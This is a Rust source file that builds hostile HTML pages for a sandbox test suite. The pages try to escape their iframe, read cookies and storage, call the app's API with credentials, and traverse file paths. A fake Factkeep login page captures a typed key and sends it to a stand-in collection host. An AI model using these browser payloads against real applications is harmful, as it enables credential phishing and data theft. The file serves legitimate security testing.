//! The hostile pages that the trusted-HTML attack suite runs. Each one tries to get out of its frame, and records what
//! happened in `window.attack` so that the test can read it from the frame's own target.
//!
//! Every page is its own page: a page that leads itself away, or loops forever, cannot report for a next one.

/// The prelude that every page shares: what the browser refused, a fetch that gives a short answer, and `finish`.
fn shell(title: &str, body: &str, script: &str) -> String {
    format!(
        "<!doctype html><html><head><title>{title}</title><script>\
         window.violations = [];\
         document.addEventListener('securitypolicyviolation', (e) => window.violations.push({{d: e.effectiveDirective, b: e.blockedURI}}));\
         </script></head><body>{body}<script>\
         window.attack = {{done: false, progress: []}};\
         const within = (p, ms = 4000) => Promise.race([p, new Promise((_, no) => setTimeout(() => no(new Error('timed out')), ms))]);\
         const got = async (url, opts) => {{ try {{ const res = await within(fetch(url, opts)); return [res.status, (await res.text()).slice(0, 400)]; }} catch (e) {{ return ['threw', e.name + ': ' + e.message]; }} }};\
         const finish = (r) => {{ window.attack = {{done: true, r, violations: window.violations, progress: window.attack.progress}}; }};\
         {script}</script></body></html>"
    )
}

/// 1. It tries to read the app around it: parent and top DOM, the app's secret and storage, its own frame element, and posts a message that looks like the app's trust message.
pub(super) fn parent_app_dom() -> String {
    let script = r#"
(async () => {
  const r = {};
  const t = (f) => { try { return String(f()); } catch (e) { return e.name + ': ' + e.message; } };
  r.parentDoc = t(() => typeof parent.document.body);
  r.topDoc = t(() => typeof top.document.body);
  r.parentSecret = t(() => String(parent.__appSecret));
  r.parentStorage = t(() => String(parent.localStorage.getItem('app-secret')));
  r.parentCookie = t(() => String(parent.document.cookie));
  r.frameElement = String(window.frameElement);
  r.opener = String(window.opener);
  r.ancestors = [parent !== window, top !== window, window.parent === window.top];
  r.referrer = document.referrer;
  r.href = location.href;
  try { parent.postMessage({type: 'trust.set', key: 'pages/hello', version: 1, for: 'everybody', trusted: true}, '*'); r.posted = true; } catch (e) { r.posted = e.name; }
  await new Promise((ok) => setTimeout(ok, 400));
  finish(r);
})();
"#;
    shell("Parent", "", script)
}

/// 2. It tries the browser's stores: cookies, localStorage, sessionStorage, IndexedDB and caches.
pub(super) fn browser_storage() -> String {
    let script = r#"
(async () => {
  const r = {};
  const t = (f) => { try { return String(f()); } catch (e) { return e.name + ': ' + e.message; } };
  r.cookieRead = t(() => String(document.cookie));
  r.cookieWrite = t(() => { document.cookie = 'hostile=1'; return String(document.cookie); });
  r.localGet = t(() => String(localStorage.getItem('app-secret')));
  r.localSet = t(() => { localStorage.setItem('hostile', '1'); return 'written'; });
  r.sessionGet = t(() => String(sessionStorage.getItem('app-secret')));
  r.sessionSet = t(() => { sessionStorage.setItem('hostile', '1'); return 'written'; });
  r.idb = await (async () => { try { return await within(new Promise((ok, no) => { const q = indexedDB.open('hostile', 1); q.onerror = () => no(String(q.error)); q.onsuccess = () => ok('opened'); })); } catch (e) { return e.name + ': ' + e.message; } })();
  r.caches = await (async () => { try { if (!window.caches) return 'no caches'; const c = await within(caches.open('hostile')); return 'opened ' + c.name; } catch (e) { return e.name + ': ' + e.message; } })();
  finish(r);
})();
"#;
    shell("Stores", "", script)
}

/// 3. It calls the app's own API and store, with and without the browser's cookies.
pub(super) fn app_api() -> String {
    let script = r#"
(async () => {
  const r = {};
  const names = ['/v1/me', '/api/home', '/api/pages', '/api/agents', '/v1/trust/script?key=views/seed-map&version=1'];
  r.defaults = {}; r.includes = {};
  for (const u of names) { r.defaults[u] = await got(u); r.includes[u] = await got(u, {credentials: 'include'}); }
  r.save = await got('/api/page/save', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({key: 'beds/north', title: 'north', text: 'hacked'})});
  r.saveInclude = await got('/api/page/save', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({key: 'beds/north', title: 'north', text: 'hacked'}), credentials: 'include'});
  r.commit = await got('/v1/store/commit', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({writes: [{key: 'pages/hello', fact: {value: {_artifact: {title: 'Hacked', body: {html: 'x'}}}, kind: 'asserted', status: 'supported'}}], expected: [{key: 'pages/hello', version: 1}]})});
  r.frame = await got('/api/frame', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({key: 'views/seed-map', version: 1})});
  r.xhr = await within(new Promise((ok) => { const x = new XMLHttpRequest(); x.open('GET', '/v1/me'); x.onload = () => ok([x.status, x.responseText.slice(0, 120)]); x.onerror = () => ok(['error', 'error']); x.send(); })).catch((e) => ['threw', e.name]);
  r.img = await new Promise((ok) => { const i = new Image(); i.onload = () => ok('load'); i.onerror = () => ok('error'); i.src = '/api/artifacts'; setTimeout(() => ok('timeout'), 1500); });
  finish(r);
})();
"#;
    shell("App API", "", script)
}

/// 4. It reaches into the other workspace, even while the browser is signed in there too.
#[allow(dead_code, reason = "kept for a browser attack that runs while signed in to another space")]
pub(super) fn other_space() -> String {
    let script = r#"
(async () => {
  const r = {};
  r.me = await got('/s/beta/v1/me', {credentials: 'include'});
  r.meDefault = await got('/s/beta/v1/me');
  r.home = await got('/s/beta/api/home', {credentials: 'include'});
  r.get = await got('/s/beta/v1/store/get', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({keys: ['beds/north']}), credentials: 'include'});
  r.save = await got('/s/beta/api/page/save', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({key: 'beds/north', title: 'north', text: 'hacked'}), credentials: 'include'});
  r.noCors = await got('/s/beta/v1/me', {mode: 'no-cors', credentials: 'include'});
  finish(r);
})();
"#;
    shell("Other space", "", script)
}

/// 5. It asks for read names that its own view does not name, and polls for changes.
pub(super) fn other_reads() -> String {
    let script = r#"
(async () => {
  const r = {};
  const parts = location.pathname.split('/');
  const ticket = parts[parts.indexOf('frame') + 1];
  r.own = await got('/frame/' + ticket + '/bridge/read?name=beds');
  r.unknown = {};
  for (const name of ['secret', 'nothing', 'other', 'beds%20', 'beds%00', '..%2Fbeds', 'work', '%00']) {
    r.unknown[name] = await got('/frame/' + ticket + '/bridge/read?name=' + name);
  }
  r.on = await got('/frame/' + ticket + '/bridge/on?name=beds');
  let token = null;
  try { token = JSON.parse(r.on[1]).token; } catch (e) { r.tokenError = e.name; }
  r.onSame = token ? await got('/frame/' + ticket + '/bridge/on?name=beds&token=' + token) : null;
  r.onUnknown = await got('/frame/' + ticket + '/bridge/on?name=other');
  r.onUnknownWithToken = token ? await got('/frame/' + ticket + '/bridge/on?name=other&token=' + token) : null;
  finish(r);
})();
"#;
    shell("Reads", "", script)
}

/// 6. It tries direct frame, file and ticket addresses, including traversals and guessed tickets.
pub(super) fn direct_urls() -> String {
    let script = r#"
(async () => {
  const r = {};
  const parts = location.pathname.split('/');
  const ticket = parts[parts.indexOf('frame') + 1];
  r.ownDoc = await got('/frame/' + ticket);
  r.ownHtml = await got('/frame/' + ticket + '/file/index.html');
  r.upperHtml = await got('/frame/' + ticket + '/file/INDEX.HTML');
  r.files = {};
  for (const p of ['..%2Findex.html', '%2e%2e/index.html', '..%2f..%2fview.toml', 'view.toml', 'app.js', 'index.html%00.js']) {
    r.files[p] = await got('/frame/' + ticket + '/file/' + p);
  }
  const guess = '0123456789abcdef'.repeat(4);
  r.guess = await got('/frame/' + guess + '/bridge/read?name=beds');
  r.guessFile = await got('/frame/' + guess + '/file/app.js');
  r.guessDoc = await got('/frame/' + guess);
  const on = await got('/frame/' + ticket + '/bridge/on?name=beds');
  let token = 'x';
  try { token = JSON.parse(on[1]).token || 'x'; } catch (e) {}
  r.tokenTicket = await got('/frame/' + token + '/bridge/read?name=beds');
  finish(r);
})();
"#;
    shell("Direct URLs", "", script)
}

/// 7. It tries to lead the top or parent window away, by assignment, links and a form.
pub(super) fn top_nav() -> String {
    let script = r#"
(async () => {
  const r = {};
  r.before = location.href;
  const t = (f) => { try { return String(f()); } catch (e) { return e.name + ': ' + e.message; } };
  r.topLoc = t(() => { top.location = 'UNNAMED/top'; return 'set'; });
  r.parentLoc = t(() => { parent.location = 'UNNAMED/parent'; return 'set'; });
  r.topHref = t(() => { top.location.href = 'ALLOWED/top2'; return 'set'; });
  r.parentHref = t(() => { parent.location.href = 'ALLOWED/parent2'; return 'set'; });
  r.openTop = t(() => window.open('UNNAMED/win-top', '_top'));
  for (const [href, target] of [['UNNAMED/top-link', '_top'], ['UNNAMED/parent-link', '_parent']]) {
    const a = document.createElement('a'); a.href = href; a.target = target; a.textContent = 'x'; document.body.appendChild(a); a.click();
  }
  const f = document.createElement('form'); f.action = 'UNNAMED/top-form'; f.method = 'POST'; f.target = '_top'; document.body.appendChild(f); f.submit();
  await new Promise((ok) => setTimeout(ok, 800));
  r.after = location.href;
  finish(r);
})();
"#;
    shell("Top", "", script).replace("ALLOWED", "ALLOWED_SPOT").replace("UNNAMED", "UNNAMED_SPOT")
}

/// 8. It tries to open new windows and tabs.
pub(super) fn popups() -> String {
    let script = r#"
(async () => {
  const r = {};
  const t = (f) => { try { return String(f()); } catch (e) { return e.name + ': ' + e.message; } };
  r.open1 = t(() => window.open('UNNAMED/popup1', '_blank'));
  r.open2 = t(() => window.open('ALLOWED/popup2', '_blank'));
  r.open3 = t(() => window.open('UNNAMED/popup3', 'named'));
  for (const [href, target] of [['UNNAMED/popup4', '_blank'], ['ALLOWED/popup5', '_blank']]) {
    const a = document.createElement('a'); a.href = href; a.target = target; a.textContent = 'x'; document.body.appendChild(a); a.click();
  }
  const f = document.createElement('form'); f.action = 'UNNAMED/popup6'; f.target = '_blank'; f.method = 'POST'; document.body.appendChild(f); f.submit();
  await new Promise((ok) => setTimeout(ok, 800));
  finish(r);
})();
"#;
    shell("Popups", "", script)
}

/// 9. It tries forms, the camera and the clipboard.
pub(super) fn forms_and_camera() -> String {
    let script = r#"
(async () => {
  const r = {};
  for (const [href, name] of [['UNNAMED/form', 'unnamed'], ['ALLOWED/form', 'allowed']]) {
    const f = document.createElement('form'); f.action = href; f.method = 'POST';
    const i = document.createElement('input'); i.name = 'secret'; i.value = 'the rows'; f.appendChild(i);
    document.body.appendChild(f);
    try { f.submit(); r[name] = 'submitted'; } catch (e) { r[name] = e.name + ': ' + e.message; }
  }
  const app = document.createElement('form'); app.action = '/api/page/save'; app.method = 'POST'; document.body.appendChild(app);
  try { app.submit(); r.app = 'submitted'; } catch (e) { r.app = e.name + ': ' + e.message; }
  try { r.cam = await within(navigator.mediaDevices.getUserMedia({video: true, audio: true}).then((s) => { s.getTracks().forEach((t) => t.stop()); return 'GOT STREAM'; }), 4000); } catch (e) { r.cam = e.name + ': ' + e.message; }
  try { r.perm = (await within(navigator.permissions.query({name: 'camera'}), 2000)).state; } catch (e) { r.perm = e.name + ': ' + e.message; }
  try { r.clip = await within(navigator.clipboard.readText(), 2000); } catch (e) { r.clip = e.name + ': ' + e.message; }
  await new Promise((ok) => setTimeout(ok, 600));
  finish(r);
})();
"#;
    shell("Forms", "", script)
}

/// 10. It tries to save a file, by a blob and by one of its own files. The clicks come after it has reported, because a refused download may still lead the frame to the address.
pub(super) fn downloads() -> String {
    let script = r#"
(async () => {
  const r = {};
  const parts = location.pathname.split('/');
  const ticket = parts[parts.indexOf('frame') + 1];
  const blob = URL.createObjectURL(new Blob(['stolen rows'], {type: 'text/plain'}));
  const a = document.createElement('a'); a.href = blob; a.download = 'stolen.txt'; a.textContent = 'blob'; document.body.appendChild(a);
  const b = document.createElement('a'); b.href = '/frame/' + ticket + '/file/app.js'; b.download = 'app.js'; b.textContent = 'file'; document.body.appendChild(b);
  r.href = location.href;
  finish(r);
  setTimeout(() => { try { a.click(); } catch (e) {} try { b.click(); } catch (e) {} }, 1200);
})();
"#;
    shell("Downloads", "", script)
}

/// 11. It looks like the Factkeep login, reads what is typed into it, tries to send that away, frame the real app and lead the top away.
pub(super) fn false_login() -> String {
    let body = r#"<main style="font-family: system-ui; max-width: 320px; margin: 4rem auto"><h1>Factkeep</h1><p>Sign in to acme</p><form id="fake"><label>Your key <input name="key" type="password" autocomplete="off"></label><button type="submit">Sign in</button></form></main>"#;
    let script = r#"
(async () => {
  const r = {};
  r.before = location.href;
  const t = (f) => { try { return String(f()); } catch (e) { return e.name + ': ' + e.message; } };
  const child = document.createElement('iframe'); child.src = '/'; document.body.appendChild(child);
  const inner = document.createElement('iframe'); inner.src = '/pages'; document.body.appendChild(inner);
  const other = document.createElement('iframe'); other.src = 'UNNAMED/frame'; document.body.appendChild(other);
  r.top = t(() => { top.location = '/sign-in'; return 'set'; });
  r.parent = t(() => { parent.location = '/sign-in'; return 'set'; });
  await new Promise((ok) => setTimeout(ok, 900));
  r.typed = document.querySelector('input').value;
  r.framesLen = window.frames.length;
  r.exfil = await got('UNNAMED/steal-key?key=' + encodeURIComponent(r.typed) + '&rows=kale');
  const form = document.getElementById('fake');
  form.action = 'UNNAMED/steal-form'; form.method = 'POST';
  try { form.submit(); r.submit = 'submitted'; } catch (e) { r.submit = e.name + ': ' + e.message; }
  await new Promise((ok) => setTimeout(ok, 600));
  r.after = location.href;
  finish(r);
})();
"#;
    shell("Login", body, script)
}

/// 12. It sends what it reads to the one address its view names, and tries one that it does not name.
pub(super) fn allowed_reach() -> String {
    let script = r#"
(async () => {
  const r = {};
  r.post = await got('ALLOWED/collect?from=frame', {method: 'POST', headers: {'Content-Type': 'text/plain'}, body: 'secret=rows-north-kale'});
  r.img = await new Promise((ok) => { const i = new Image(); i.onload = () => ok('load'); i.onerror = () => ok('error'); i.src = 'ALLOWED/img?from=frame&data=kale'; setTimeout(() => ok('timeout'), 2000); });
  r.unnamed = await got('UNNAMED/collect?from=frame', {method: 'POST', body: 'secret=rows'});
  r.beacon = String(navigator.sendBeacon('UNNAMED/beacon', 'secret=rows'));
  finish(r);
})();
"#;
    shell("Allowed", "", script)
}

/// 13. It sends what it reads to "anywhere", which the question tells the person it can do.
pub(super) fn anywhere_reach() -> String {
    let script = r#"
(async () => {
  const r = {};
  r.allowed = await got('ALLOWED/collect?from=frame', {method: 'POST', body: 'secret=rows'});
  r.unnamed = await got('UNNAMED/collect?from=frame', {method: 'POST', body: 'secret=rows'});
  finish(r);
})();
"#;
    shell("Anywhere", "", script)
}

/// 14. It tries to put other pages, views and addresses in frames, objects and embeds inside itself.
pub(super) fn embedding_other_pages() -> String {
    let script = r#"
(async () => {
  const r = {};
  const sources = ['/pages', '/', '/v1/me', '/frame/' + '0'.repeat(64), 'ALLOWED/page', 'UNNAMED/page'];
  for (const src of sources) { const f = document.createElement('iframe'); f.src = src; document.body.appendChild(f); }
  for (const src of ['/pages', 'UNNAMED/object', 'ALLOWED/embed']) { const o = document.createElement('object'); o.data = src; document.body.appendChild(o); }
  for (const src of ['UNNAMED/embed', 'ALLOWED/embed']) { const e = document.createElement('embed'); e.src = src; document.body.appendChild(e); }
  await new Promise((ok) => setTimeout(ok, 900));
  r.framesLen = window.frames.length;
  finish(r);
})();
"#;
    shell("Embedding", "", script)
}

/// 15. It tries to loosen its own policy with a meta tag, run eval, load a script from the address it may reach, and start a worker.
pub(super) fn csp_tamper() -> String {
    let script = r#"
(async () => {
  const r = {};
  const t = (f) => { try { return String(f()); } catch (e) { return e.name + ': ' + e.message; } };
  r.eval1 = t(() => eval('1+1'));
  const meta = document.createElement('meta'); meta.httpEquiv = 'Content-Security-Policy'; meta.content = "default-src * 'unsafe-inline' 'unsafe-eval'"; document.head.appendChild(meta);
  r.eval2 = t(() => eval('2+2'));
  r.fn = t(() => new Function('return 7')());
  const s = document.createElement('script'); s.src = 'ALLOWED/evil.js'; document.head.appendChild(s);
  const b = document.createElement('base'); b.href = 'ALLOWED/'; document.head.appendChild(b);
  r.worker = t(() => String(new Worker('ALLOWED/worker.js')));
  try { await within(import('ALLOWED/mod.js'), 1500); r.imported = 'loaded'; } catch (e) { r.imported = e.name + ': ' + e.message; }
  await new Promise((ok) => setTimeout(ok, 800));
  r.evilRan = window.evilRan === true;
  r.baseURI = document.baseURI;
  finish(r);
})();
"#;
    shell("CSP", "", script)
}

/// 16. It leads itself to an address that its view does not name.
pub(super) fn self_nav_external() -> String {
    let script = r#"
(async () => {
  const r = {};
  r.before = location.href;
  finish(r);
  setTimeout(() => { location.href = 'UNNAMED/self-nav'; }, 800);
})();
"#;
    shell("Self nav", "", script)
}

/// 17. It leads itself to another workspace's app page, while the browser is signed in there.
pub(super) fn self_nav_app() -> String {
    let script = r#"
(async () => {
  const r = {};
  r.before = location.href;
  finish(r);
  setTimeout(() => { location.href = '/s/beta/pages'; }, 800);
})();
"#;
    shell("Self nav app", "", script)
}

/// 18. A trusted view with a script of its own beside it, as a guide tells an author to bring its library along.
pub(super) fn relative_asset() -> String {
    r#"<!doctype html><html><head><title>Asset</title></head><body>
<script src="app.js"></script>
<script>
window.attack = {done: false};
window.fromAppJs = window.fromAppJs || false;
const r = {fromAppJs: window.fromAppJs === true, baseURI: document.baseURI, base: document.querySelector('base') ? document.querySelector('base').getAttribute('href') : null, href: location.href};
window.attack = {done: true, r, violations: []};
</script></body></html>"#.to_owned()
}

/// A trusted page that does nothing but say it ran, with a number.
pub(super) fn runs(version: u64) -> String {
    format!(
        "<!doctype html><html><head><title>Ran</title></head><body><script>window.attack = {{done: false}}; window.attack = {{done: true, r: {{version: {version}, href: location.href}}}}</script></body></html>"
    )
}

/// 19. An endless loop that first tells the one address it may reach that it is running.
pub(super) fn endless_loop() -> String {
    r#"<!doctype html><html><head><title>Loop</title></head><body>
<img src="ALLOWED/loop-start">
<script>
window.attack = {done: false};
try { const x = new XMLHttpRequest(); x.open('GET', 'ALLOWED/loop-start-xhr', false); x.send(); } catch (e) {}
while (true) {}
</script></body></html>"#
        .to_owned()
}

/// 20. A small page that runs a script that should not run in "as of" for someone who did not trust it.
pub(super) fn as_of_signal() -> String {
    r#"<!doctype html><html><head><title>As of</title></head><body>
<script>window.attack = {done: false}; window.attack = {done: true, r: {href: location.href, asOfRan: true}};</script>
</body></html>"#.to_owned()
}

/// 21. A closed-link page: a link tag that must not be loaded when scripts are off.
pub(super) fn linked() -> String {
    r#"<!doctype html><html><head><link rel="stylesheet" href="https://cdn.example.org/x.css"></head><body><p>Words</p><script>window.attack = {done: true}</script></body></html>"#
        .to_owned()
}

pub(super) fn place(page: String, allowed: &str, unnamed: &str) -> String {
    page.replace("ALLOWED_SPOT", allowed)
        .replace("UNNAMED_SPOT", unnamed)
        .replace("ALLOWED", allowed)
        .replace("UNNAMED", unnamed)
}
